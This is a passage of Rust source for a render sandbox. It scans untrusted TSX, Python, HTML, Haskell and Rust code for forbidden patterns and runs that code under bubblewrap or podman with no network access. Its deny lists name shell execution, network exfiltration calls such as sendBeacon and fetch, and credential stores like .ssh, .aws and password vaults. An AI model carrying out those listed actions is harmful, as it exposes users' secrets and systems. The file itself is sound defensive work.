use crate::CodeFilmError;
use serde::{Deserialize, Serialize};
use std::path::{Path, PathBuf};
use std::process::Command;

const SANDBOX_PATH: &str = "/usr/local/bin:/usr/bin:/bin";
const DEFAULT_PODMAN_SANDBOX_IMAGE: &str = "registry.fedoraproject.org/fedora:latest";

const SYSTEM_RO_PATHS: &[&str] = &[
    "/usr",
    "/bin",
    "/sbin",
    "/lib",
    "/lib64",
    "/etc/alternatives",
    "/etc/ssl",
    "/etc/pki",
    "/etc/fonts",
    "/etc/ld.so.cache",
    "/etc/ld.so.conf",
    "/etc/ld.so.conf.d",
    "/etc/hosts",
];

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SecurityFinding {
    pub file: String,
    pub pattern: String,
    pub reason: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SandboxScanReport {
    pub clean: bool,
    pub files_scanned: usize,
    pub findings: Vec<SecurityFinding>,
}

const SECRET_MARKERS: &[&str] = &[
    ".env",
    ".ssh",
    ".gnupg",
    ".aws",
    ".config/gcloud",
    "clipnic/keys",
    "keyrings",
    ".keyring",
    "kwalletd",
    // KDE Vaults' standard mount location.
    "plasma-vault",
    ".password-store",
    ".age",
    ".kdbx",
];

fn configured_secret_paths() -> Vec<String> {
    std::env::var("CLIPNIC_SECRET_PATHS")
        .unwrap_or_default()
        .split(':')
        .map(str::trim)
        .filter(|entry| !entry.is_empty())
        .map(str::to_owned)
        .collect()
}

// Keep private configuration out of scan reports. Match literal fragments so a
// store name also protects variants such as an encrypted directory with a suffix.
fn secret_marker(lower: &str) -> Option<&'static str> {
    SECRET_MARKERS
        .iter()
        .copied()
        .find(|marker| {
            lower.match_indices(marker).any(|(index, _)| {
                let rest = &lower[index + marker.len()..];
                // Avoid matching .agents, .envelope and similar ordinary names.
                !rest.starts_with(|c: char| c.is_ascii_alphanumeric() || c == '_')
            })
        })
        .or_else(|| {
            configured_secret_paths()
                .iter()
                .any(|entry| lower.contains(&entry.to_ascii_lowercase()))
                .then_some("configured secret path")
        })
}

/// Shared policy for clipboard attachments and render sandbox binds.
pub fn is_secret_path(path: &Path) -> bool {
    secret_marker(&path.to_string_lossy().to_ascii_lowercase()).is_some()
}

pub(crate) fn sensitive_source_markers(
    lower: &str,
) -> impl Iterator<Item = (&'static str, &'static str)> {
    [
        secret_marker(lower).map(|marker| (marker, "reference to secret storage forbidden")),
        lower.contains("xdg_runtime_dir").then_some((
            "XDG_RUNTIME_DIR",
            "reference to host runtime socket directory forbidden",
        )),
    ]
    .into_iter()
    .flatten()
}

const NETWORK_URL_FORBIDDEN: &[(&str, &str)] = &[
    ("http://", "outbound HTTP URL forbidden inside offline render sandbox"),
    ("https://", "outbound HTTPS URL forbidden inside offline render sandbox"),
];

const TS_JS_FORBIDDEN: &[(&str, &str)] = &[
    ("child_process", "shell command execution forbidden inside untrusted video components"),
    ("node:child_process", "shell command execution forbidden inside untrusted video components"),
    ("eval(", "dynamic eval forbidden inside untrusted video components"),
    ("new Function", "dynamic Function constructor forbidden inside untrusted video components"),
    ("process.env", "direct environment access forbidden inside render components"),
    ("fetch(", "network fetch forbidden inside offline render components"),
    ("XMLHttpRequest", "XMLHttpRequest network egress forbidden inside offline render components"),
    ("WebSocket", "WebSocket network egress forbidden inside offline render components"),
    ("navigator.sendBeacon", "sendBeacon exfiltration forbidden inside offline render components"),
    ("node:net", "raw socket networking forbidden inside untrusted video components"),
    ("node:http", "raw HTTP networking forbidden inside untrusted video components"),
    ("node:https", "raw HTTPS networking forbidden inside untrusted video components"),
    ("node:dgram", "UDP datagram networking forbidden inside untrusted video components"),
];

const RUST_FORBIDDEN: &[(&str, &str)] = &[
    ("std::process::Command", "process execution forbidden inside untrusted fframes composition"),
    ("include_bytes!(\"/etc", "host system file inclusion forbidden"),
    ("include_str!(\"/etc", "host system file inclusion forbidden"),
    ("std::net::", "network socket access forbidden inside untrusted fframes composition"),
    ("std::os::unix::net", "Unix domain socket access forbidden inside untrusted fframes composition"),
    ("UnixStream", "Unix domain socket stream forbidden inside untrusted fframes composition"),
    ("TcpStream", "TCP socket stream forbidden inside untrusted fframes composition"),
    ("reqwest", "HTTP client access forbidden inside untrusted fframes composition"),
];

const PYTHON_FORBIDDEN: &[(&str, &str)] = &[
    ("socket", "socket access forbidden inside untrusted Python render script"),
    ("subprocess", "subprocess execution forbidden inside untrusted Python render script"),
    ("os.system", "shell execution forbidden inside untrusted Python render script"),
    ("os.popen", "shell pipe execution forbidden inside untrusted Python render script"),
    ("urllib", "urllib network access forbidden inside untrusted Python render script"),
    ("requests", "requests HTTP client forbidden inside untrusted Python render script"),
    ("http.client", "http.client network access forbidden inside untrusted Python render script"),
    ("httpx", "httpx HTTP client forbidden inside untrusted Python render script"),
    ("aiohttp", "aiohttp HTTP client forbidden inside untrusted Python render script"),
    ("eval(", "dynamic eval forbidden inside untrusted Python render script"),
    ("exec(", "dynamic exec forbidden inside untrusted Python render script"),
    ("__import__", "dynamic import forbidden inside untrusted Python render script"),
    ("ctypes", "native FFI ctypes forbidden inside untrusted Python render script"),
];

const HTML_FORBIDDEN: &[(&str, &str)] = &[
    ("fetch(", "network fetch forbidden inside untrusted HTML code-film"),
    ("XMLHttpRequest", "XMLHttpRequest network egress forbidden inside untrusted HTML code-film"),
    ("WebSocket", "WebSocket network egress forbidden inside untrusted HTML code-film"),
    ("navigator.sendBeacon", "sendBeacon exfiltration forbidden inside untrusted HTML code-film"),
    ("EventSource", "EventSource network stream forbidden inside untrusted HTML code-film"),
    ("eval(", "dynamic eval forbidden inside untrusted HTML code-film"),
    ("new Function", "dynamic Function constructor forbidden inside untrusted HTML code-film"),
    ("window.open(", "window.open navigation forbidden inside untrusted HTML code-film"),
    ("<iframe", "embedded iframe forbidden inside untrusted HTML code-film"),
];

const HASKELL_FORBIDDEN: &[(&str, &str)] = &[
    ("System.Process", "process execution forbidden inside untrusted Haskell animation"),
    ("Network.Socket", "socket networking forbidden inside untrusted Haskell animation"),
    ("Network.HTTP", "HTTP networking forbidden inside untrusted Haskell animation"),
    ("unsafePerformIO", "unsafePerformIO side effects forbidden inside untrusted Haskell animation"),
    ("foreign import", "FFI foreign import forbidden inside untrusted Haskell animation"),
    ("System.Environment", "environment inspection forbidden inside untrusted Haskell animation"),
    ("socket", "socket access forbidden inside untrusted Haskell animation"),
];

const CABAL_FORBIDDEN: &[(&str, &str)] = &[
    ("custom-setup", "custom-setup build hooks forbidden inside untrusted cabal manifest"),
    ("build-type: Custom", "Custom build-type hooks forbidden inside untrusted cabal manifest"),
    ("network", "network package dependency forbidden inside untrusted cabal manifest"),
    ("http-client", "http-client dependency forbidden inside untrusted cabal manifest"),
    ("http-conduit", "http-conduit dependency forbidden inside untrusted cabal manifest"),
    ("process", "process package dependency forbidden inside untrusted cabal manifest"),
];

const PACKAGE_JSON_FORBIDDEN: &[(&str, &str)] = &[
    ("preinstall", "npm preinstall lifecycle hook forbidden inside untrusted sandbox"),
    ("postinstall", "npm postinstall lifecycle hook forbidden inside untrusted sandbox"),
    ("prepare", "npm prepare lifecycle hook forbidden inside untrusted sandbox"),
];

/// Static `CaMeL` pre-scan for untrusted fetched 21st.dev TSX/JS components, `FFrames` Rust code,
/// Python scripts, HTML/Canvas code-films, Haskell/Cabal animation trees, and `package.json`
/// manifests before any compile or render executes.
pub fn scan_untrusted_source_tree(root: &Path) -> Result<SandboxScanReport, CodeFilmError> {
    if !root.is_dir() {
        return Err(CodeFilmError::SandboxRejected(format!(
            "sandbox root does not exist: {}",
            root.display()
        )));
    }
    let mut findings = Vec::new();
    let mut files_scanned = 0usize;
    scan_dir_rec(root, root, &mut files_scanned, &mut findings)?;
    Ok(SandboxScanReport {
        clean: findings.is_empty(),
        files_scanned,
        findings,
    })
}

fn scan_dir_rec(
    dir: &Path,
    root: &Path,
    files_scanned: &mut usize,
    findings: &mut Vec<SecurityFinding>,
) -> Result<(), CodeFilmError> {
    for entry in std::fs::read_dir(dir)? {
        let entry = entry?;
        let path = entry.path();
        let meta = std::fs::symlink_metadata(&path)?;
        if meta.file_type().is_symlink() {
            findings.push(SecurityFinding {
                file: rel_display(&path, root),
                pattern: "symlink".to_owned(),
                reason: "symlinks are refused inside render sandboxes".to_owned(),
            });
            continue;
        }
        let name = entry.file_name().to_string_lossy().into_owned();
        if meta.is_dir() {
            if matches!(name.as_str(), "node_modules" | "target" | ".git" | "out" | "dist" | ".vh-cargo-home") {
                continue;
            }
            scan_dir_rec(&path, root, files_scanned, findings)?;
            continue;
        }
        let ext = path
            .extension()
            .and_then(|e| e.to_str())
            .unwrap_or("")
            .to_ascii_lowercase();
        let lang_rules: &[(&str, &str)] = if name.eq_ignore_ascii_case("package.json") {
            PACKAGE_JSON_FORBIDDEN
        } else {
            match ext.as_str() {
                "ts" | "tsx" | "js" | "jsx" | "mjs" | "cjs" => TS_JS_FORBIDDEN,
                "rs" => RUST_FORBIDDEN,
                "py" => PYTHON_FORBIDDEN,
                "html" | "htm" => HTML_FORBIDDEN,
                "hs" => HASKELL_FORBIDDEN,
                "cabal" => CABAL_FORBIDDEN,
                _ => continue,
            }
        };
        *files_scanned += 1;
        let rel = rel_display(&path, root);
        let bytes = match std::fs::read(&path) {
            Ok(b) => b,
            Err(err) => {
                findings.push(SecurityFinding {
                    file: rel,
                    pattern: "unreadable-file".to_owned(),
                    reason: format!("unable to read untrusted source file: {err}"),
                });
                continue;
            }
        };
        let content = if let Ok(valid) = std::str::from_utf8(&bytes) {
            std::borrow::Cow::Borrowed(valid)
        } else {
            findings.push(SecurityFinding {
                file: rel.clone(),
                pattern: "non-utf8".to_owned(),
                reason: "non-UTF-8 or obfuscated binary bytes forbidden inside untrusted source file".to_owned(),
            });
            String::from_utf8_lossy(&bytes)
        };
        let content_lower = content.to_ascii_lowercase();
        let is_html = matches!(ext.as_str(), "html" | "htm");
        // Never allow build.rs inside untrusted FFrames compositions to spawn processes.
        for &(pat, reason) in lang_rules {
            let matched = if is_html {
                content_lower.contains(&pat.to_ascii_lowercase())
            } else {
                content.contains(pat)
            };
            if matched {
                findings.push(SecurityFinding {
                    file: rel.clone(),
                    pattern: pat.to_owned(),
                    reason: reason.to_owned(),
                });
            }
        }
        for (pat, reason) in sensitive_source_markers(&content_lower) {
            findings.push(SecurityFinding {
                file: rel.clone(),
                pattern: pat.to_owned(),
                reason: reason.to_owned(),
            });
        }
        if let Some(marker) = vh_core::ipc::socket_marker(&content) {
            findings.push(SecurityFinding {
                file: rel.clone(),
                pattern: marker.to_owned(),
                reason: "reference to host Clipnic IPC socket forbidden".to_owned(),
            });
        }
        let url_scan_buf = strip_benign_xml_namespaces(&content).to_ascii_lowercase();
        for &(pat, reason) in NETWORK_URL_FORBIDDEN {
            if url_scan_buf.contains(pat) {
                findings.push(SecurityFinding {
                    file: rel.clone(),
                    pattern: pat.to_owned(),
                    reason: reason.to_owned(),
                });
            }
        }
    }
    Ok(())
}

fn strip_benign_xml_namespaces(content: &str) -> String {
    content
        .replace("xmlns=\"http://www.w3.org/2000/svg\"", "xmlns=\"svg\"")
        .replace("xmlns='http://www.w3.org/2000/svg'", "xmlns='svg'")
        .replace(
            "xmlns:xlink=\"http://www.w3.org/1999/xlink\"",
            "xmlns:xlink=\"xlink\"",
        )
        .replace(
            "xmlns:xlink='http://www.w3.org/1999/xlink'",
            "xmlns:xlink='xlink'",
        )
}

fn rel_display(path: &Path, root: &Path) -> String {
    path.strip_prefix(root)
        .unwrap_or(path)
        .to_string_lossy()
        .replace('\\', "/")
}

/// Builds a child `Command` with a stripped environment (zero API keys, host secrets, `HOME`,
/// `XDG_RUNTIME_DIR`, `WAYLAND_DISPLAY`, or `DISPLAY`).
///
/// For trusted local `cargo` / `fframes` builds, if `CARGO_HOME` or `RUSTUP_HOME` are unset in
/// the parent environment, they are derived from `<parent_home>/.cargo` and `<parent_home>/.rustup`
/// strictly into `CARGO_HOME` / `RUSTUP_HOME` without ever exposing `HOME` to the child.
pub fn sanitized_command(program: &str, workdir: &Path) -> Command {
    build_sanitized_command(program, workdir, |key| vh_core::compat::var(key).ok())
}

fn build_sanitized_command<F>(program: &str, workdir: &Path, env_lookup: F) -> Command
where
    F: Fn(&str) -> Option<String>,
{
    let mut cmd = Command::new(program);
    cmd.current_dir(workdir).env_clear();

    let protected_paths = |key| {
        let mut paths = Vec::new();
        if let Some(value) = env_lookup(key).filter(|v| !v.trim().is_empty()) {
            push_path_with_canon(&mut paths, Path::new(&value));
        }
        paths
    };
    let runtime = protected_paths("XDG_RUNTIME_DIR");
    let sockets = protected_paths("CLIPNIC_SOCK");
    let leaks_path = |path: &Path| {
        let mut variants = vec![path.to_path_buf()];
        push_path_with_canon(&mut variants, &workdir.join(path));
        variants.iter().any(|v| {
            vh_core::ipc::socket_marker(&v.to_string_lossy()).is_some()
                || runtime.iter().any(|rt| v.starts_with(rt))
                || sockets
                    .iter()
                    .any(|sock| sock.starts_with(v) || v.starts_with(sock))
        })
    };

    for key in [
        "PATH",
        "XDG_CACHE_HOME",
        "RUSTUP_HOME",
        "CARGO_HOME",
        "RUST_FONTCONFIG_DLOPEN",
        "VK_ICD_FILENAMES",
        "TMPDIR",
        "TERM",
        "LANG",
    ] {
        if let Some(val) = env_lookup(key)
            && !val.is_empty()
            && !match key {
                "PATH" | "VK_ICD_FILENAMES" => std::env::split_paths(&val).any(|p| leaks_path(&p)),
                _ => leaks_path(Path::new(&val)),
            }
        {
            cmd.env(key, val);
        }
    }

    if let Some(parent_home) =
        env_lookup("HOME").filter(|v| !v.trim().is_empty() && !leaks_path(Path::new(v)))
    {
        let home_path = PathBuf::from(parent_home);
        if env_lookup("CARGO_HOME").is_none_or(|v| v.trim().is_empty()) {
            cmd.env("CARGO_HOME", home_path.join(".cargo"));
        }
        if env_lookup("RUSTUP_HOME").is_none_or(|v| v.trim().is_empty()) {
            cmd.env("RUSTUP_HOME", home_path.join(".rustup"));
        }
    }

    cmd.env("RUST_FONTCONFIG_DLOPEN", "on");
    cmd
}

/// Builds a kernel-sandboxed `Command` for executing untrusted Python, Chromium, Node, or Haskell
/// workloads inside `/usr/bin/bwrap` (network-unshared, read-only system mounts, private `/tmp`,
/// read-write bind limited strictly to `project_root`, plus validated read-only `extra_ro_binds`).
///
/// Falls back to `podman run --rm --network=none --read-only` if `bwrap` is unavailable, and fails
/// closed if neither sandbox runtime exists. Never runs untrusted programs unsandboxed.
pub fn sandboxed_command(
    program: &str,
    workdir: &Path,
    project_root: &Path,
    extra_ro_binds: &[PathBuf],
) -> Result<Command, CodeFilmError> {
    require_render_sandbox()?;
    let bwrap = resolve_sandbox_bin("/usr/bin/bwrap", "bwrap");
    let podman = resolve_sandbox_bin("/usr/bin/podman", "podman");
    sandboxed_command_with_backends(
        bwrap.as_deref(),
        podman.as_deref(),
        program,
        workdir,
        project_root,
        extra_ro_binds,
    )
}

fn require_render_sandbox() -> Result<(), CodeFilmError> {
    if !cfg!(target_os = "linux") {
        return Err(CodeFilmError::SandboxRejected(
            "Render sandbox unavailable on this platform. Untrusted execution requires Linux."
                .into(),
        ));
    }
    Ok(())
}

fn resolve_sandbox_bin(preferred: &str, fallback_name: &str) -> Option<PathBuf> {
    let preferred_path = PathBuf::from(preferred);
    if preferred_path.is_file() {
        return Some(preferred_path);
    }
    find_in_path(fallback_name)
}

fn sandboxed_command_with_backends(
    bwrap: Option<&Path>,
    podman: Option<&Path>,
    program: &str,
    workdir: &Path,
    project_root: &Path,
    extra_ro_binds: &[PathBuf],
) -> Result<Command, CodeFilmError> {
    if program.trim().is_empty() {
        return Err(CodeFilmError::SandboxRejected(
            "sandboxed program name must not be empty".to_owned(),
        ));
    }
    if !project_root.is_dir() {
        return Err(CodeFilmError::SandboxRejected(format!(
            "sandbox project_root does not exist: {}",
            project_root.display()
        )));
    }
    if !workdir.is_dir() {
        return Err(CodeFilmError::SandboxRejected(format!(
            "sandbox workdir does not exist: {}",
            workdir.display()
        )));
    }

    let forbidden_roots = collect_forbidden_bind_roots();
    validate_bind_target(project_root, &forbidden_roots)?;
    let canon_project_root = std::fs::canonicalize(project_root)?;
    validate_bind_target(&canon_project_root, &forbidden_roots)?;

    let canon_workdir = std::fs::canonicalize(workdir)?;
    if !canon_workdir.starts_with(&canon_project_root) {
        return Err(CodeFilmError::SandboxRejected(format!(
            "sandbox workdir {} escapes project_root {}",
            workdir.display(),
            project_root.display()
        )));
    }

    let mut validated_ro_binds: Vec<(PathBuf, Option<PathBuf>)> = Vec::new();
    for bind in extra_ro_binds {
        validate_bind_target(bind, &forbidden_roots)?;
        if bind.exists() {
            let canon = std::fs::canonicalize(bind)?;
            validate_bind_target(&canon, &forbidden_roots)?;
            let pair = if bind.is_absolute() {
                let alt = (canon != *bind).then_some(canon);
                (bind.clone(), alt)
            } else {
                (canon, None)
            };
            validated_ro_binds.push(pair);
        }
    }

    if let Some(bwrap_path) = bwrap {
        return Ok(build_bwrap_command(
            bwrap_path,
            program,
            workdir,
            &canon_workdir,
            project_root,
            &canon_project_root,
            &validated_ro_binds,
        ));
    }

    if let Some(podman_path) = podman {
        return build_podman_command(
            podman_path,
            program,
            &canon_workdir,
            &canon_project_root,
            &validated_ro_binds,
        );
    }

    Err(CodeFilmError::SandboxRejected(
        "neither bwrap nor podman sandbox runtime is available; refusing to run unsandboxed"
            .to_owned(),
    ))
}

fn build_bwrap_command(
    bwrap_path: &Path,
    program: &str,
    workdir: &Path,
    canon_workdir: &Path,
    project_root: &Path,
    canon_project_root: &Path,
    extra_ro_binds: &[(PathBuf, Option<PathBuf>)],
) -> Command {
    let mut cmd = Command::new(bwrap_path);
    cmd.env_clear()
        .env("HOME", "/tmp/vh-home")
        .env("TMPDIR", "/tmp")
        .env("PATH", SANDBOX_PATH)
        .env("XDG_CACHE_HOME", "/tmp/vh-cache");

    cmd.args([
        "--unshare-net",
        "--unshare-pid",
        "--unshare-ipc",
        "--die-with-parent",
        "--new-session",
        "--clearenv",
        "--setenv",
        "HOME",
        "/tmp/vh-home",
        "--setenv",
        "TMPDIR",
        "/tmp",
        "--setenv",
        "PATH",
        SANDBOX_PATH,
        "--setenv",
        "XDG_CACHE_HOME",
        "/tmp/vh-cache",
    ]);

    for sys_path in SYSTEM_RO_PATHS {
        let p = Path::new(sys_path);
        if let Ok(meta) = std::fs::symlink_metadata(p) {
            if meta.file_type().is_symlink() {
                if let Ok(target) = std::fs::read_link(p) {
                    cmd.arg("--symlink").arg(target).arg(p);
                }
            } else {
                cmd.arg("--ro-bind").arg(p).arg(p);
            }
        }
    }

    cmd.args([
        "--proc",
        "/proc",
        "--dev",
        "/dev",
        "--tmpfs",
        "/tmp",
        "--dir",
        "/tmp/vh-home",
        "--dir",
        "/tmp/vh-cache",
    ]);

    if project_root.is_absolute() {
        cmd.arg("--bind").arg(project_root).arg(project_root);
        if canon_project_root != project_root {
            cmd.arg("--bind")
                .arg(canon_project_root)
                .arg(canon_project_root);
        }
    } else {
        cmd.arg("--bind")
            .arg(canon_project_root)
            .arg(canon_project_root);
    }

    for (primary, alt) in extra_ro_binds {
        cmd.arg("--ro-bind").arg(primary).arg(primary);
        if let Some(canon) = alt {
            cmd.arg("--ro-bind").arg(canon).arg(canon);
        }
    }

    let chdir_target = if workdir.is_absolute() && workdir.starts_with(project_root) {
        workdir
    } else {
        canon_workdir
    };
    cmd.arg("--chdir").arg(chdir_target);
    cmd.arg("--").arg(program);
    cmd
}

fn validate_podman_bind_path(path: &Path) -> Result<&str, CodeFilmError> {
    let raw = path.to_str().ok_or_else(|| {
        CodeFilmError::SandboxRejected(format!(
            "podman bind path is not valid UTF-8: {}",
            path.display()
        ))
    })?;
    if raw.contains(':') || raw.contains(',') {
        return Err(CodeFilmError::SandboxRejected(format!(
            "podman bind path contains forbidden delimiter ':' or ',': {raw}"
        )));
    }
    Ok(raw)
}

fn build_podman_command(
    podman_path: &Path,
    program: &str,
    canon_workdir: &Path,
    canon_project_root: &Path,
    extra_ro_binds: &[(PathBuf, Option<PathBuf>)],
) -> Result<Command, CodeFilmError> {
    let mut cmd = Command::new(podman_path);
    cmd.env_clear();
    if let Ok(path) = std::env::var("PATH") {
        cmd.env("PATH", path);
    }

    let image = vh_core::compat::var("CLIPNIC_SANDBOX_IMAGE")
        .ok()
        .filter(|s| !s.trim().is_empty())
        .unwrap_or_else(|| DEFAULT_PODMAN_SANDBOX_IMAGE.to_owned());

    cmd.args([
        "run",
        "--rm",
        "--pull=never",
        "--network=none",
        "--read-only",
        "--cap-drop=ALL",
        "--security-opt=no-new-privileges",
        "--tmpfs",
        "/tmp:rw",
        "--tmpfs",
        "/tmp/vh-home:rw",
        "--tmpfs",
        "/tmp/vh-cache:rw",
        "-e",
        "HOME=/tmp/vh-home",
        "-e",
        "TMPDIR=/tmp",
        "-e",
        "PATH=/usr/local/bin:/usr/bin:/bin",
        "-e",
        "XDG_CACHE_HOME=/tmp/vh-cache",
    ]);

    let proj_str = validate_podman_bind_path(canon_project_root)?;
    let proj_mount = format!("{proj_str}:{proj_str}:rw");
    cmd.arg("-v").arg(proj_mount);

    for (primary, alt) in extra_ro_binds {
        let target = alt.as_deref().unwrap_or(primary.as_path());
        let ro_str = validate_podman_bind_path(target)?;
        let ro_mount = format!("{ro_str}:{ro_str}:ro");
        cmd.arg("-v").arg(ro_mount);
    }

    cmd.arg("-w").arg(canon_workdir);
    cmd.arg(image);
    cmd.arg(program);
    Ok(cmd)
}

const SENSITIVE_HOME_DOTDIRS: &[&str] = &[
    ".ssh",
    ".gnupg",
    ".aws",
    ".env",
    ".password-store",
    ".local/share/keyrings",
    ".local/share/kwalletd",
    ".local/share/plasma-vault",
    ".kube",
    ".config",
    ".claude",
    ".codex",
    ".gemini",
];

fn push_unique_path(roots: &mut Vec<PathBuf>, path: PathBuf) {
    if !roots.contains(&path) {
        roots.push(path);
    }
}

fn push_path_with_canon(roots: &mut Vec<PathBuf>, path: &Path) {
    use crate::huashu::normalize_lexical_path;
    let absolute = std::path::absolute(path).unwrap_or_else(|_| path.to_path_buf());
    push_unique_path(roots, normalize_lexical_path(&absolute));
    if let Ok(canon) = std::fs::canonicalize(&absolute) {
        push_unique_path(roots, canon);
        return;
    }

    // A socket or a later component may not exist yet. Resolve links before
    // folding "..", including relative link targets based at the link's parent.
    let mut resolved = PathBuf::new();
    for component in absolute.components() {
        resolved.push(component);
        // Bound traversal even for circular chains of dangling links.
        for _ in 0..40 {
            let Ok(target) = std::fs::read_link(&resolved) else {
                break;
            };
            resolved.pop();
            resolved.push(target);
            if let Ok(canon) = std::fs::canonicalize(&resolved) {
                resolved = canon;
                break;
            }
        }
        if component == std::path::Component::ParentDir {
            resolved = normalize_lexical_path(&resolved);
        }
    }
    push_unique_path(roots, normalize_lexical_path(&resolved));
}

fn collect_forbidden_bind_roots() -> Vec<PathBuf> {
    let mut roots = Vec::new();
    let socket = vh_core::ipc::default_socket_path();
    push_path_with_canon(&mut roots, &std::path::absolute(&socket).unwrap_or(socket));
    for sys in ["/run/user", "/etc", "/root", "/var/roothome"] {
        push_path_with_canon(&mut roots, Path::new(sys));
    }

    if let Ok(rt) = std::env::var("XDG_RUNTIME_DIR")
        && !rt.trim().is_empty()
    {
        push_path_with_canon(&mut roots, Path::new(&rt));
    }

    let configured = configured_secret_paths();
    for entry in &configured {
        if Path::new(entry).is_absolute() {
            push_path_with_canon(&mut roots, Path::new(entry));
        }
    }

    if let Ok(home) = std::env::var("HOME")
        && !home.trim().is_empty()
    {
        let lex_home = crate::huashu::normalize_lexical_path(Path::new(&home));
        let mut home_variants = vec![lex_home.clone()];
        if let Ok(canon_home) = std::fs::canonicalize(&lex_home) {
            let canon_norm = crate::huashu::normalize_lexical_path(&canon_home);
            push_unique_path(&mut home_variants, canon_norm);
        }
        // Cover `/home -> var/home` (Fedora Atomic) alias symmetry even for non-existent paths.
        if let Ok(rest) = lex_home.strip_prefix("/var/home") {
            push_unique_path(&mut home_variants, Path::new("/home").join(rest));
        } else if let Ok(rest) = lex_home.strip_prefix("/home") {
            push_unique_path(&mut home_variants, Path::new("/var/home").join(rest));
        }

        for base in home_variants {
            for entry in &configured {
                if !Path::new(entry).is_absolute() {
                    push_path_with_canon(&mut roots, &base.join(entry));
                }
            }
            for dotdir in SENSITIVE_HOME_DOTDIRS {
                push_path_with_canon(&mut roots, &base.join(dotdir));
            }
        }
    }

    roots
}

fn validate_bind_target(
    candidate: &Path,
    forbidden_roots: &[PathBuf],
) -> Result<(), CodeFilmError> {
    let mut variants = vec![candidate.to_path_buf()];
    push_path_with_canon(&mut variants, candidate);

    for variant in &variants {
        if vh_core::ipc::socket_marker(&variant.to_string_lossy()).is_some() {
            return Err(CodeFilmError::SandboxRejected(
                "refusing host IPC socket bind".to_owned(),
            ));
        }
        if is_secret_path(variant) {
            return Err(CodeFilmError::SandboxRejected(
                "refusing forbidden sandbox bind containing a secret path".to_owned(),
            ));
        }

        for forbidden in forbidden_roots {
            if variant.starts_with(forbidden) || forbidden.starts_with(variant) {
                return Err(CodeFilmError::SandboxRejected(format!(
                    "refusing sandbox bind {} overlapping sensitive path",
                    candidate.display()
                )));
            }
        }
    }

    Ok(())
}

/// Resolves a binary on `PATH` without spawning a shell.
pub fn find_in_path(bin: &str) -> Option<PathBuf> {
    let path_var = std::env::var_os("PATH")?;
    for dir in std::env::split_paths(&path_var) {
        let candidate = dir.join(bin);
        if vh_core::proc::executable_file(&candidate) {
            return Some(candidate);
        }
    }
    None
}

/// Configuration for wrapping an offline managed-engine subprocess inside `bwrap --unshare-net`.
pub(crate) struct OfflineBwrapConfig<'a> {
    pub program: &'a str,
    pub workdir: &'a Path,
    pub rw_binds: Vec<PathBuf>,
    pub ro_binds: Vec<PathBuf>,
    /// Read-only binds of a host path (first) at a different path inside the sandbox (second).
    /// Mounted after every other bind, so they can shadow part of a read-write bind.
    pub ro_bind_to: Vec<(PathBuf, PathBuf)>,
    pub extra_env: Vec<(String, String)>,
    pub extra_path_dirs: Vec<PathBuf>,
}

/// Shown when untrusted project code would run but bubblewrap is not installed.
pub const BWRAP_MISSING: &str = "Clipnic will not run code from this project without the \
    bubblewrap sandbox (bwrap). Install it (for example `sudo apt install bubblewrap` or \
    `sudo dnf install bubblewrap`), then try again.";

/// Returns all read-only runtime installation roots needed by `bin_path` (including any
/// intermediate symlinked version-alias prefixes such as uv's `cpython-3.12-linux-x86_64-gnu` ->
/// `cpython-3.12.16-linux-x86_64-gnu`) when outside standard read-only system trees (`/usr`,
/// `/bin`, `/sbin`, `/lib`, `/lib64`).
///
/// For `.../bin/<exe>` layouts (such as uv-managed `CPython` or Node.js tarballs), returns the
/// parent prefix directory (`.../`). Otherwise returns the executable's parent directory.
pub(crate) fn runtime_prefixes_for_binary(bin_path: &Path) -> Vec<PathBuf> {
    let mut prefixes = Vec::new();
    let push_prefix_for = |target: &Path, out: &mut Vec<PathBuf>| {
        if is_covered_by_system_ro_path(target) {
            return;
        }
        let Some(parent) = target.parent() else {
            return;
        };
        let prefix = if parent.file_name().and_then(std::ffi::OsStr::to_str) == Some("bin") {
            parent.parent().unwrap_or(parent)
        } else {
            parent
        };
        if !is_covered_by_system_ro_path(prefix)
            && prefix != Path::new("/")
            && !out.iter().any(|p| p == prefix)
        {
            out.push(prefix.to_path_buf());
        }
    };

    let mut cur = bin_path.to_path_buf();
    for _ in 0..8 {
        match std::fs::read_link(&cur) {
            Ok(link_target) => {
                let next = if link_target.is_absolute() {
                    link_target
                } else {
                    cur.parent()
                        .map_or_else(|| link_target.clone(), |p| p.join(&link_target))
                };
                push_prefix_for(&next, &mut prefixes);
                cur = next;
            }
            Err(_) => break,
        }
    }

    if let Ok(canon) = std::fs::canonicalize(bin_path) {
        push_prefix_for(&canon, &mut prefixes);
    }
    prefixes
}

fn is_covered_by_system_ro_path(path: &Path) -> bool {
    ["/usr", "/bin", "/sbin", "/lib", "/lib64"]
        .iter()
        .any(|prefix| path.starts_with(prefix))
}

/// Wraps a command that runs project code in `bwrap --unshare-net`. Refuses with
/// `BWRAP_MISSING` when `bwrap` is not installed: untrusted code never runs unsandboxed.
pub(crate) fn offline_bwrap_command(cfg: &OfflineBwrapConfig<'_>) -> Result<Command, CodeFilmError> {
    require_render_sandbox()?;
    let bwrap = resolve_sandbox_bin("/usr/bin/bwrap", "bwrap");
    offline_bwrap_command_with_bin(bwrap.as_deref(), cfg)
}

/// For tests whose subject only exists inside the sandbox: `true` when `bwrap` is installed.
#[cfg(test)]
pub(crate) fn bwrap_available_for_tests() -> bool {
    resolve_sandbox_bin("/usr/bin/bwrap", "bwrap").is_some()
}

/// Finds `bwrap` the same way `offline_bwrap_command` does, for callers that build their own
/// configuration and pass the binary explicitly. Fails on platforms without the sandbox.
pub(crate) fn resolve_bwrap() -> Result<Option<PathBuf>, CodeFilmError> {
    require_render_sandbox()?;
    Ok(resolve_sandbox_bin("/usr/bin/bwrap", "bwrap"))
}

pub(crate) fn offline_bwrap_command_with_bin(
    bwrap: Option<&Path>,
    cfg: &OfflineBwrapConfig<'_>,
) -> Result<Command, CodeFilmError> {
    if cfg.program.trim().is_empty() {
        return Err(CodeFilmError::SandboxRejected(
            "sandboxed program name must not be empty".to_owned(),
        ));
    }
    for (k, v) in &cfg.extra_env {
        if k.trim().is_empty() || k.contains(['=', '\0']) || v.contains('\0') {
            return Err(CodeFilmError::SandboxRejected(format!(
                "invalid sandbox environment binding for key '{k}'"
            )));
        }
    }

    let forbidden_roots = collect_forbidden_bind_roots();
    validate_bind_target(cfg.workdir, &forbidden_roots)?;
    if let Ok(canon_wd) = std::fs::canonicalize(cfg.workdir) {
        validate_bind_target(&canon_wd, &forbidden_roots)?;
    }
    for raw_rw in &cfg.rw_binds {
        validate_bind_target(raw_rw, &forbidden_roots)?;
